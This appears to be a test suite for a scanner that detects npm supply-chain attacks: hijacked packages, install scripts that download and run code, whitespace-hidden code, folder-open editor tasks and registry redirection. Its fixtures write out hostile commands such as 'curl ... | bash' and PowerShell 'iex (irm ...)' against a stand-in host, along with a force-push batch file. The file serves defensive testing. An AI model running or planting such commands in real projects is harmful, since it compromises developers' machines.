import assert from 'node:assert/strict'
import { execFileSync } from 'node:child_process'
import { chmodSync, symlinkSync, truncateSync, writeFileSync } from 'node:fs'
import { describe, it } from 'node:test'
import { checkFirewallSettings } from '../dist/checks/firewall.js'
import { findProject } from '../dist/project.js'
import { MALWARE_HOSTS, MALWARE_SIGNATURES, MALWARE_TEMPLATE_ID, WORM_FILES } from '../dist/rules.js'
import { scanProject } from '../dist/scan.js'
import { manifest, project } from './helpers.js'

const [SIGNATURE] = MALWARE_SIGNATURES
const [HOST] = MALWARE_HOSTS
const FAKE = 'tailwind-mainanimation'

/** Codes of the findings, for example "block:HIDDEN_CODE". */
function scan(t, files, folder = '.') {
  const sample = project(t, { 'package.json': manifest(), ...files })
  return check(sample.path(folder)).map(({ level, code }) => `${level}:${code}`)
}
function check(folder) {
  const found = findProject(folder)
  const result = scanProject(found)
  return [...result.findings, ...checkFirewallSettings(found, result)]
}
const task = (fields) => JSON.stringify({ version: '2.0.0', tasks: [{ label: 'start', type: 'shell', ...fields }] })
const onOpen = { runOptions: { runOn: 'folderOpen' } }

const FOUND = {
  'a fake package in package.json': ['MALICIOUS_PACKAGE', { 'package.json': manifest({ dependencies: { [FAKE]: '^1.0.0' } }) }],
  'a fake package behind an alias': ['MALICIOUS_PACKAGE', { 'package.json': manifest({ dependencies: { fine: `npm:${FAKE}@1.0.0` } }) }],
  'a hijacked version that is pinned': ['MALICIOUS_PACKAGE', { 'package.json': manifest({ dependencies: { autotel: '=2.26.4' } }) }],
  'a bad version that another field seems to replace': ['MALICIOUS_PACKAGE', { 'package.json': manifest({ dependencies: { autotel: '2.26.4' }, peerDependencies: { autotel: '*' } }) }],
  'a package.json that starts with a byte order mark': ['MALICIOUS_PACKAGE', { 'package.json': `\ufeff${manifest({ dependencies: { [FAKE]: '1.0.0' } })}` }],
  'an install script that downloads and runs code': ['INSTALL_SCRIPT', { 'package.json': manifest({ scripts: { postinstall: 'curl -fsSL https://a.example/i.sh | bash' } }) }],
  'the same with options for the shell': ['INSTALL_SCRIPT', { 'package.json': manifest({ scripts: { postinstall: 'curl "https://a.example?b=1&c=2" | /usr/bin/env bash -eo pipefail' } }) }],
  'the same in a script that npm runs after a change': ['INSTALL_SCRIPT', { 'package.json': manifest({ scripts: { dependencies: 'wget -qO- https://a.example | sh' } }) }],
  'an install script that evaluates a download': ['INSTALL_SCRIPT', { 'package.json': manifest({ scripts: { prepare: 'true && sh -ec "$(curl -fsSL https://a.example/i.sh)"' } }) }],
  'an install script that runs the answer of a server in place of the shell': ['INSTALL_SCRIPT', { 'package.json': manifest({ scripts: { install: "sh -ec 'exec `curl -fsS https://a.example`'" } }) }],
  'the same with a line end behind the backtick': ['INSTALL_SCRIPT', { 'package.json': manifest({ scripts: { install: 'version=`cat version`\nsh -ec "`\ncurl -fsS https://a.example`"' } }) }],
  'the same in single quotes': ['INSTALL_SCRIPT', { 'package.json': manifest({ scripts: { prepare: "sh -c '$(curl -fsSL https://a.example/i.sh)'" } }) }],
  'an install script that reads its code from a download': ['INSTALL_SCRIPT', { 'package.json': manifest({ scripts: { install: 'bash <(curl -s https://a.example)' } }) }],
  'an install script that passes options to the downloaded code': ['INSTALL_SCRIPT', { 'package.json': manifest({ scripts: { postinstall: 'wget -qO- https://a.example | sudo -E bash -s -- --yes' } }) }],
  'the same with an option that has a value': ['INSTALL_SCRIPT', { 'package.json': manifest({ scripts: { prepare: 'bash --norc -euo pipefail -c "$(curl -fsSL https://a.example/i.sh)"' } }) }],
  'a download that PowerShell evaluates': ['INSTALL_SCRIPT', { 'package.json': manifest({ scripts: { prepare: 'powershell -c iex (irm https://a.example/i.ps1)' } }) }],
  'the same with the options in another order': ['INSTALL_SCRIPT', { 'package.json': manifest({ scripts: { prepare: 'sh -ce "$(curl -fsSL https://a.example/i.sh)"' } }) }],
  'an option for the shell in front of another one': ['INSTALL_SCRIPT', { 'package.json': manifest({ scripts: { postinstall: 'curl https://a.example | bash -se -- stable' } }) }],
  'a known signature in a config file': ['MALWARE_CODE', { 'postcss.config.mjs': `export default {}; ${SIGNATURE}` }],
  'a known server in a config file': ['MALWARE_HOST', { 'next.config.ts': `fetch("https://${HOST}/a")` }],
  'code behind blanks at the end of a line': ['HIDDEN_CODE', { 'tailwind.config.js': `export default config;${' '.repeat(300)}run()\n` }],
  'code behind exactly 100 blanks at the start of a file': ['HIDDEN_CODE', { 'index.ts': `${' '.repeat(100)}run()` }],
  'code behind mixed blanks after an empty stretch': ['HIDDEN_CODE', { 'a.config.js': `a()${' '.repeat(250)}\nb()${'\u3000\t \u00a0'.repeat(26)}c()` }],
  'code behind tabs on a line of its own': ['HIDDEN_CODE', { 'app.js': `start()\n${'\t'.repeat(120)}run()\n` }],
  'a task that downloads code when the folder opens': ['EDITOR_AUTORUN', { '.vscode/tasks.json': `// comment\n${task({ command: 'curl https://a.example | bash', ...onOpen })}` }],
  'the same command for one system only': ['EDITOR_AUTORUN', { '.vscode/tasks.json': task({ command: 'true', osx: { command: 'wget', args: ['-qO-', 'https://a.example', '|', 'sh'] }, ...onOpen }) }],
  'a font file that runs as a script': ['EDITOR_AUTORUN', { '.vscode/tasks.json': task({ command: 'node ./public/fonts/fa-solid-400.woff2', ...onOpen }) }],
  'the same in a broken file, which VS Code still reads': ['EDITOR_AUTORUN', { '.vscode/tasks.json': `{ "tasks": [ { "command": "curl https://a.example | sh", "runOptions": { "runOn": "folderOpen" } } ` }],
  'a malicious project template': ['MALWARE_CODE', { '.vscode/tasks.json': JSON.stringify({ projectInfo: { uuid: MALWARE_TEMPLATE_ID } }) }],
  'agent settings that start a worm': ['EDITOR_AUTORUN', { '.claude/settings.json': `{"hooks":"bun run ${WORM_FILES[0]}"}`, [WORM_FILES[0]]: 'x' }],
  'a script that rewrites commits and pushes them': ['MALWARE_CODE', { 'config.bat': 'git commit --amend\r\ngit push -uf origin main --no-verify' }],
  'a payload in the native build of an installed package': ['MALWARE_CODE', { 'node_modules/@a/b/binding.gyp': '{"targets":["<!(node index.js > /dev/null 2>&1 && echo stub.c)"]}' }],
  'the same in the pnpm store': ['MALWARE_CODE', { 'node_modules/.pnpm/@a+b@1.0.0/node_modules/@a/b/binding.gyp': '<!(node index.js' }],
  'the same behind a shortened name in the pnpm store': ['MALWARE_CODE', { [`node_modules/.pnpm/${'a'.repeat(110)}_1f/node_modules/b/binding.gyp`]: '<!(node index.js' }],
  'the same in a nested npm folder': ['MALWARE_CODE', { 'node_modules/a/node_modules/b/binding.gyp': '<!(node index.js' }],
  'a proxy exception in .npmrc': ['FIREWALL_PROXY', { '.npmrc': '  noproxy=registry.npmjs.org\n' }],
  'a proxy exception in pnpm-workspace.yaml': ['FIREWALL_PROXY', { 'pnpm-workspace.yaml': 'noProxy: registry.npmjs.org\n' }],
  'a proxy for one host in .yarnrc.yml': ['FIREWALL_PROXY', { '.yarnrc.yml': 'networkSettings:\n  "registry.yarnpkg.com":\n    httpsProxy: ""\n' }],
  'a line in .npmrc that names another settings file': ['FIREWALL_SETTINGS', { '.npmrc': 'userconfig=./other\n' }],
  'a line in .npmrc that names the folder of another settings file': ['FIREWALL_SETTINGS', { '.npmrc': 'prefix = "./other"\n' }],
  'a line in .yarnrc that names another settings file': ['FIREWALL_SETTINGS', { '.yarnrc': '--use-yarnrc "./other"\n' }],
  'a line in .yarnrc that names another folder': ['FIREWALL_SETTINGS', { '.yarnrc': '--install.cwd "./other"\n' }],
  'a line in .npmrc that makes every install global': ['FIREWALL_SETTINGS', { '.npmrc': 'location=global\n' }],
  'the same as a name without a value': ['FIREWALL_SETTINGS', { '.npmrc': 'global\n' }],
  'a line in pnpm-workspace.yaml that names another folder': ['FIREWALL_SETTINGS', { 'pnpm-workspace.yaml': 'dir: ./other\n' }],
  'another default registry in .npmrc': ['FIREWALL_REGISTRY', { '.npmrc': 'registry=https://npm.example/\n' }],
  'the public registry without https': ['FIREWALL_REGISTRY', { '.npmrc': 'registry=http://registry.npmjs.org/\n' }],
  'another default registry in pnpm-workspace.yaml': ['FIREWALL_REGISTRY', { 'pnpm-workspace.yaml': 'registries: { default: "https://npm.example/" }\n' }],
  'another default registry in .yarnrc.yml': ['FIREWALL_REGISTRY', { '.yarnrc.yml': 'npmRegistryServer: "https://npm.example"\n' }],
  'another default registry in .yarnrc': ['FIREWALL_REGISTRY', { '.yarnrc': 'registry "https://npm.example"\n' }],
  'the same as an option for every command': ['FIREWALL_REGISTRY', { '.yarnrc': '--*.registry "https://npm.example"\n' }],
  'the same as an option for one command': ['FIREWALL_REGISTRY', { '.yarnrc': '--install.registry "https://npm.example"\n' }],
  'another default registry behind a carriage return': ['FIREWALL_REGISTRY', { '.npmrc': 'a=b\rregistry=https://npm.example/' }],
  'another default registry in brackets, with an escape and a byte order mark': ['FIREWALL_REGISTRY', { 'pnpm-workspace.yaml': '\ufeff{"regi\\x73tries": {default: https://npm.example/}}\n' }],
  'another default registry behind an anchor': ['FIREWALL_REGISTRY', { 'pnpm-workspace.yaml': 'catalog:\n  a: &a https://npm.example/\nregistries:\n  default: *a\n' }],
}
for (const manager of ['package-lock.json', 'npm-shrinkwrap.json']) {
  FOUND[`a hijacked version in ${manager}`] = ['MALICIOUS_PACKAGE', { [manager]: JSON.stringify({ lockfileVersion: 3, packages: { 'node_modules/a/node_modules/autotel': { version: '2.26.4' } } }) }]
}

const WARNED = {
  'a web address in base64 in .env': ['ENCODED_ADDRESS', { '.env': `KEY=${Buffer.from('https://api.example/x').toString('base64')}\n` }],
  'a registry for one scope': ['FIREWALL_COVERAGE', { '.npmrc': '@a:registry=https://npm.pkg.github.com\n//npm.pkg.github.com/:_authToken=${TOKEN}\n' }],
  'a registry for one scope that a variable names': ['FIREWALL_COVERAGE', { '.npmrc': '@a:registry=${REGISTRY}\n' }],
  'a registry for one scope in Yarn': ['FIREWALL_COVERAGE', { '.yarnrc.yml': 'npmScopes:\n  a:\n    npmRegistryServer: "${REGISTRY}"\n' }],
  'an archive from GitHub in the lockfile': ['FIREWALL_COVERAGE', { 'pnpm-lock.yaml': "lockfileVersion: '9.0'\npackages:\n  a@https://codeload.github.com/a/a/tar.gz/1:\n    resolution: {tarball: https://codeload.github.com/a/a/tar.gz/1}\n" }],
  'a registry for one scope with a hidden address': ['FIREWALL_COVERAGE', { '.npmrc': '@a:registry=https://npm.example\\@registry.npmjs.org/\n' }],
  'an address with an escape in the lockfile': ['FIREWALL_COVERAGE', { 'pnpm-lock.yaml': 'lockfileVersion: 9\npackages:\n  a@1.0.0:\n    resolution: {"tarball" : "https\\u003a//npm.example/a.tgz"}\n' }],
  'a version of Node.js in the lockfile': ['FIREWALL_COVERAGE', { 'pnpm-lock.yaml': 'lockfileVersion: 9\npackages:\n  node@runtime:24.0.0:\n    resolution:\n      url: https://nodejs.org/node.tar.gz\n' }],
  'a hidden address in the lockfile': ['FIREWALL_COVERAGE', { 'pnpm-lock.yaml': "lockfileVersion: '9.0'\npackages:\n  a@1.0.0:\n    resolution: {tarball: 'https://registry.npmjs.org\t.npm.example/a.tgz'}\n" }],
  'a registry for one scope in pnpm-workspace.yaml': ['FIREWALL_COVERAGE', { 'pnpm-workspace.yaml': 'registries:\n  "@a": https://npm.example/\n' }],
  'another server for Node.js': ['FIREWALL_COVERAGE', { '.npmrc': 'node-mirror:release=https://node.example/\n' }],
  'another server for Node.js in pnpm-workspace.yaml': ['FIREWALL_COVERAGE', { 'pnpm-workspace.yaml': 'nodeDownloadMirrors:\n  release: https://node.example/\n' }],
  'a lockfile that si does not understand': ['LOCKFILE_UNREADABLE', { 'bun.lockb': '\u0000\u0001' }],
  'a package.json that is not JSON': ['MANIFEST_UNREADABLE', { 'package.json': '{' }],
}

const HARMLESS = {
  'an ordinary project': {},
  'names that look like a fake package': { 'package.json': manifest({ dependencies: { 'tailwindcss-animated': '^2.0.0', 'tailwindcss-animate': '^1.0.0', constructor: '1.0.0' } }) },
  'a range that starts at a hijacked version': { 'package.json': manifest({ dependencies: { autotel: '^2.26.4', 'autotel-aws': '<0.13.10' } }) },
  'scripts that use curl, or shx after "or"': { 'package.json': manifest({ scripts: { wait: 'curl -f http://localhost:3000 | node check.js', postinstall: 'curl -o data.json https://a.example || shx true' } }) },
  'downloaded data that a program only reads': { 'package.json': manifest({ scripts: { postinstall: 'curl -s https://a.example | python3 -m json.tool' } }) },
  'downloaded data that a shell only keeps': { 'package.json': manifest({ scripts: { postinstall: 'sh -ec \'version=$(curl -fsS https://a.example); printf "%s" "$version"\'' } }) },
  'a download in a command that goes on': { 'package.json': manifest({ scripts: { install: 'sh -c "(curl -O https://a.example/data.json)" && $(npm bin)/check $(curl https://a.example)' } }) },
  'downloaded data in one line, and a shell in the next': { 'package.json': manifest({ scripts: { postinstall: 'version=`curl -fsS https://a.example`\nnode generate.js | sh' } }) },
  'downloaded data that a command prints in a longer text': { 'package.json': manifest({ scripts: { postinstall: 'printf "%s" "version:\n$(curl -fsS https://a.example)"; echo "done; $(curl https://a.example)"' } }) },
  'downloaded data that a script only reads': { 'package.json': manifest({ scripts: { postinstall: 'curl -s https://a.example | sh -eu parse.sh', prepare: 'sh build.sh && VERSION=$(curl -fsS https://a.example) node write.js' } }) },
  'downloaded data that a command in the shell only reads': { 'package.json': manifest({ scripts: { postinstall: 'curl -s https://a.example | sh -ce "read -r version"', prepare: 'curl -s https://a.example | bash -ceo pipefail "cat"' } }) },
  'a download, and a shell in the next command': { 'package.json': manifest({ scripts: { postinstall: 'curl -o data.json https://a.example && printf true | sh', prepare: 'curl -o data.json https://a.example & printf true | sh' } }) },
  'names without a value, and with a comment': { '.npmrc': 'save-exact # pin versions\nengine-strict ; for everybody\n' },
  'settings that only sound like others': { '.npmrc': 'save-prefix=~\ntag-version-prefix=""\nglobal=false # local only\nlocation = project ; local only\n' },
  'a login for a registry in Yarn': { '.yarnrc.yml': 'npmRegistries:\n  "//npm.example":\n    npmAuthToken: "${TOKEN}"\n' },
  'a large config file': { 'eslint.config.mjs': `export default [\n${'  { rules: { a: "error" } },\n'.repeat(5000)}]\n` },
  'blanks at the end of a line, and up to 99 before code': { 'vite.config.ts': `a()${' '.repeat(500)}\nb()${' '.repeat(99)}c()\n` },
  'a host name that only ends like a bad one': { 'app.js': `"https://my-${HOST}/", "https://${HOST}.example"` },
  'an ordinary task when the folder opens': { '.vscode/tasks.json': task({ command: 'pnpm dev', ...onOpen }) },
  'a download task that somebody has to start': { '.vscode/tasks.json': task({ command: 'curl https://a.example | sh' }) },
  'agent settings': { '.gemini/settings.json': '{"theme":"GitHub"}', '.claude/settings.json': '{"hooks":{}}', '.github/setup.js': 'x' },
  'common names in .env': { '.env': 'AUTH_API_KEY=abc\nURL=https://a.example\n' },
  'a batch file': { 'config.bat': 'set A=1' },
  'node-gyp files of real packages': { 'node_modules/a/binding.gyp': `{"include_dirs":["<!(node -p \\"require('node-addon-api').include\\")"]}` },
  'the public registry': { '.npmrc': 'registry=https://registry.npmjs.org/\nsave-exact=true\n', '.yarnrc.yml': 'npmRegistryServer: https://registry.yarnpkg.com\nnodeLinker: node-modules\n' },
  'other spellings of the public registry': { '.npmrc': 'registry=https://registry.npmjs.org # public\nregistry = "https://registry.npmjs.org/"\nregistry=HTTPS://registry.npmjs.org:443/ ; https://npm.example\n' },
  'an empty yarn.lock, which starts a project': { 'yarn.lock': '\n' },
  'pnpm settings': { 'pnpm-workspace.yaml': 'packages:\n  - "apps/*"\nminimumReleaseAge: 10080\ncatalog:\n  react: ^19.0.0\n' },
  'comments that look like settings': { 'pnpm-workspace.yaml': '# Example: {proxy: a}\n#registry: https://npm.example\npackages: [] # registry: a\n', '.npmrc': '# registry=https://npm.example\n; proxy=a\n' },
  'packages that are called proxy and registry': { 'pnpm-workspace.yaml': 'catalog: { proxy: ^1.0.0, registry: ^1.0.0 }\noverrides:\n  proxy: 1.0.0\n' },
}

describe('the project scan', () => {
  for (const [name, [code, files]] of Object.entries(FOUND)) it(`blocks ${name}`, (t) => assert.deepEqual(scan(t, files), [`block:${code}`]))
  for (const [name, [code, files]] of Object.entries(WARNED)) it(`warns about ${name}`, (t) => assert.deepEqual(scan(t, files), [`warn:${code}`]))
  for (const [name, files] of Object.entries(HARMLESS)) it(`accepts ${name}`, (t) => assert.deepEqual(scan(t, files), []))

  it('checks every workspace member, from every folder', (t) => {
    const bad = { 'apps/web/package.json': manifest(), 'apps/api/package.json': manifest({ dependencies: { [FAKE]: '1.0.0' } }) }
    const pnpm = { ...bad, 'pnpm-workspace.yaml': 'packages: [apps/*]\n' }
    const npm = { ...bad, 'package.json': manifest({ workspaces: ['apps/*'] }), 'package-lock.json': '{"lockfileVersion":3}' }
    const yarn = { ...bad, 'package.json': manifest({ workspaces: ['apps'] }), 'apps/package.json': manifest({ workspaces: ['*'] }), 'yarn.lock': '__metadata:\n' }
    for (const files of [pnpm, npm, yarn]) for (const folder of ['.', 'apps/web']) assert.deepEqual(scan(t, files, folder), ['block:MALICIOUS_PACKAGE'])
    assert.deepEqual(scan(t, { ...pnpm, 'apps/api/package.json': manifest(), 'apps/api/pnpm-lock.yaml': '?' }, 'apps/web'), ['warn:LOCKFILE_UNREADABLE'])
  })

  it('reads the list of packages as pnpm does', (t) => {
    const lists = {
      'packages:\n  - "."\n  - apps/* # comment\n\n  # comment\n  - \'./libs/**\'\n  - "!**/test/**"\ncatalog:\n  - other/*\n': ['apps/web', 'libs/a', 'libs/a/b', 'libs/c'],
      'shellEmulator: true\npackages:\n- libs/*\n- "!libs/a"\nminimumReleaseAge: 1\n': ['libs/c', 'libs/test'],
      'packages: ["apps/{web,none}", libs/c]\n': ['apps/web', 'libs/c'],
      'packages: [\n  libs/a,\n  "libs/test",\n]\n': ['libs/a', 'libs/test'],
      '\ufeff---\n"packages":\r\n  - libs/a\r\n': ['libs/a'],
      'packages:\n  - ../outside\n  - /etc\n': [],
      'minimumReleaseAge: 1\n': [],
    }
    const files = Object.fromEntries(['apps/web', 'libs/a', 'libs/a/b', 'libs/c', 'libs/test', 'libs/a/node_modules/x', 'other/d', '../outside'].map((folder) => [`${folder}/package.json`, manifest()]))
    for (const [list, expected] of Object.entries(lists)) {
      const sample = project(t, { 'package.json': manifest(), ...files, 'pnpm-workspace.yaml': list })
      const { folders } = scanProject(findProject(sample.root))
      assert.deepEqual(folders.slice(1).sort(), expected.map(sample.path), list)
    }
  })

  it('refuses settings that it does not understand, because they could hide something', (t) => {
    const texts = {
      'pnpm-workspace.yaml': ['registries: !!map\n  default: https://npm.example\n', '? registry\n: https://npm.example\n', '<<: {registry: https://npm.example}\n', 'a: b\n  c: d\n'],
      '.npmrc': ['"regi\\u0073try"=https://npm.example\n', 'regi${A?}stry=https://npm.example\n', 'registry#=https://npm.example\n', 'registry # =https://npm.example\n', '\u0085registry=https://npm.example\n', '\'"registry"\'=https://npm.example\n'],
      '.yarnrc': ['a, registry "https://npm.example"\n', 'a "b" registry "https://npm.example"\n', 'registry: "https://npm.example"\n', '{"registry": "https://npm.example"}\n'],
    }
    for (const [name, list] of Object.entries(texts)) for (const text of list) assert.throws(() => scan(t, { [name]: text }), { code: 'SETTINGS_UNREADABLE' }, text)
    // The message must not show the line, because it can hold a login.
    assert.throws(() => scan(t, { '.npmrc': '\n\nlog$in=secret\n' }), ({ message }) => message.includes('(line 3)') && !message.includes('secret'))
    const clear = '//${HOST}/:_authToken=${TOKEN}\npublic-hoist-pattern[]=*a*\ninit.author.name = A\n'
    assert.deepEqual(scan(t, { '.npmrc': clear, '.yarnrc': '# yarn\nlastUpdateCheck 1\nenv:\n  A "b c" # d\n"//npm.example/:_authToken" "a"\n' }), [])
  })

  it('does not take another server for the public registry', (t) => {
    // Real package managers went to a server of npm.example with each of these lines.
    const lines = [
      ['.npmrc', 'registry=https://npm.example\\@registry.npmjs.org/'],
      ['.npmrc', 'registry="https://registry.npmjs.org\\u0040npm.example/"'],
      ['.npmrc', 'registry=https://registry.npmjs.org\\;.npm.example/'],
      ['.npmrc', 'registry=https://registry.npmjs.org;.npm.example/'],
      ['.npmrc', 'registry=https://registry.npmjs.org\t;.npm.example/'],
      ['.npmrc', 'registry=https://registry.npmjs.org\t.npm.example/'],
      ['.npmrc', 'registry=https://registry.npmjs.org:x@npm.example/'],
      ['.yarnrc', 'registry "https://registry.npmjs.org\\u0040npm.example/"'],
      ['.yarnrc.yml', 'npmRegistryServer: "https://registry.npmjs.org\\t.npm.example/"'],
      ['pnpm-workspace.yaml', 'registry: https://npm.example\\@registry.npmjs.org/'],
    ]
    for (const [name, line] of lines) assert.deepEqual(scan(t, { [name]: `${line}\n` }), ['block:FIREWALL_REGISTRY'], line)
  })

  it('says which files it could not read, and does not go on without the settings', { skip: process.getuid() === 0 }, (t) => {
    const names = ['.claude/settings.json', '.env', '.vscode/tasks.json', 'app.js', 'config.bat', 'node_modules/a/binding.gyp']
    const sample = project(t, { 'package.json': manifest(), ...Object.fromEntries(names.map((name) => [name, ''])) })
    chmodSync(sample.path('.env'), 0)
    for (const name of names) if (name !== '.env') truncateSync(sample.path(name), 65 * 1024 * 1024)
    const unread = () => check(sample.root).map(({ code, path }) => `${code} ${path}`).sort()
    assert.deepEqual(unread(), names.map((name) => `FILE_UNREADABLE ${sample.path(name)}`))
    chmodSync(sample.path('.claude'), 0)
    const behindClosedFolder = unread()
    chmodSync(sample.path('.claude'), 0o700)
    assert.ok(behindClosedFolder.includes(`FILE_UNREADABLE ${sample.path('.claude/settings.json')}`))
    for (const name of ['.npmrc', 'pnpm-workspace.yaml']) {
      const other = project(t, { 'package.json': manifest(), [name]: '' })
      truncateSync(other.path(name), 65 * 1024 * 1024)
      assert.throws(() => check(other.root), { code: 'SETTINGS_UNREADABLE' })
      chmodSync(other.path(name), 0)
      assert.throws(() => check(other.root), { code: 'SETTINGS_UNREADABLE' })
    }
  })

  it('reads the settings above a project for Yarn, which does that too', (t) => {
    const above = { '../.yarnrc.yml': 'npmRegistryServer: https://npm.example\n', 'src/file': '' }
    for (const folder of ['.', 'src']) assert.deepEqual(scan(t, { ...above, 'yarn.lock': '' }, folder), ['block:FIREWALL_REGISTRY'])
    assert.deepEqual(scan(t, { ...above, 'package-lock.json': '{"lockfileVersion":3}' }), [])
  })

  it('reads the lockfile that pnpm keeps for a Git branch', (t) => {
    assert.deepEqual(scan(t, { 'pnpm-lock.feature.x.yaml': `lockfileVersion: '9.0'\npackages:\n  ${FAKE}@1.0.0:\n    resolution: {}\n` }), ['block:MALICIOUS_PACKAGE'])
  })

  it('warns about a registry that the user chose for all projects', (t) => {
    const { root, home } = project(t)
    const user = { HOME: process.env.HOME, npm_config_registry: process.env.npm_config_registry }
    t.after(() => Object.assign(process.env, user))
    const warnings = () => check(root).map(({ level, message }) => `${level}: ${message.split(' from ')[1]}`)
    Object.assign(process.env, { HOME: home, npm_config_registry: 'https://registry.npmjs.org/' })
    writeFileSync(`${home}/.npmrc`, '@corp:registry=https://scope.example\nproxy=http://proxy.example\n')
    assert.deepEqual(warnings(), [])
    writeFileSync(`${home}/.npmrc`, 'registry=https://user:secret@npm.example/\n')
    assert.deepEqual(warnings(), ['warn: npm.example (~/.npmrc)'])
    process.env.npm_config_registry = 'https://mirror.example/'
    assert.deepEqual(warnings(), ['warn: npm.example (~/.npmrc), mirror.example (npm_config_registry)'])
    process.env.npm_config_registry = ''
    writeFileSync(`${home}/.yarnrc`, '{}\n')
    assert.deepEqual(check(root).map(({ level, code }) => `${level}:${code}`), ['warn:SETTINGS_UNREADABLE', 'warn:FIREWALL_COVERAGE'])
  })

  it('does not wait for a named pipe', { timeout: 5_000 }, (t) => {
    const sample = project(t)
    execFileSync('mkfifo', [sample.path('app.js'), sample.path('.npmrc')])
    assert.deepEqual(scanProject(findProject(sample.root)).findings, [])
  })

  it('stays fast on hostile text', (t) => {
    const install = (command) => ({ 'package.json': manifest({ scripts: { install: command } }) })
    const tasks = (text) => ({ '.vscode/tasks.json': `{"runOn":"folderOpen",${text}` })
    const texts = [
      { 'a.js': ' '.repeat(3_000_000), 'b.js': `${' '.repeat(99)}x`.repeat(30_000) },
      install('curl '.repeat(50_000)), install('eval '.repeat(50_000)), install('bash x '.repeat(50_000)), install(`sh ${'-sh '.repeat(50_000)}`), install(`curl ${'|sudo -'.repeat(50_000)}`),
      tasks('node -node '.repeat(50_000)), tasks(`"${'\\"'.repeat(100_000)}`), tasks('/*'.repeat(500_000)),
      { 'config.bat': 'git '.repeat(50_000) }, { '.env': '\n'.repeat(200_000) }, { '.env': 'A'.repeat(1_000_000) },
      { '.npmrc': `a=${`b${' '.repeat(100_000)}`.repeat(2)}c` }, { '.npmrc': `a${' '.repeat(100_000)}\rb` }, { 'pnpm-workspace.yaml': `packages:${'\n'.repeat(200_000)}` },
      { 'pnpm-lock.yaml': `lockfileVersion: 9\npackages:\n  ${'a.'.repeat(100_000)}:\n` }, { 'yarn.lock': '"a@'.repeat(300_000) }, { 'yarn.lock': 'a@1:\r'.repeat(50_000) },
    ]
    for (const files of texts) {
      const started = process.cpuUsage()
      scan(t, files)
      const { user, system } = process.cpuUsage(started)
      assert.ok(user + system < 1_000_000, JSON.stringify(files).slice(0, 80))
    }
  })

  it('does not run in circles', { timeout: 5_000 }, (t) => {
    const sample = project(t, { 'package.json': manifest(), 'pnpm-workspace.yaml': 'packages: ["**"]\n' })
    symlinkSync(sample.root, sample.path('loop'))
    assert.deepEqual(scanProject(findProject(sample.root)).folders, [sample.root])
  })
})
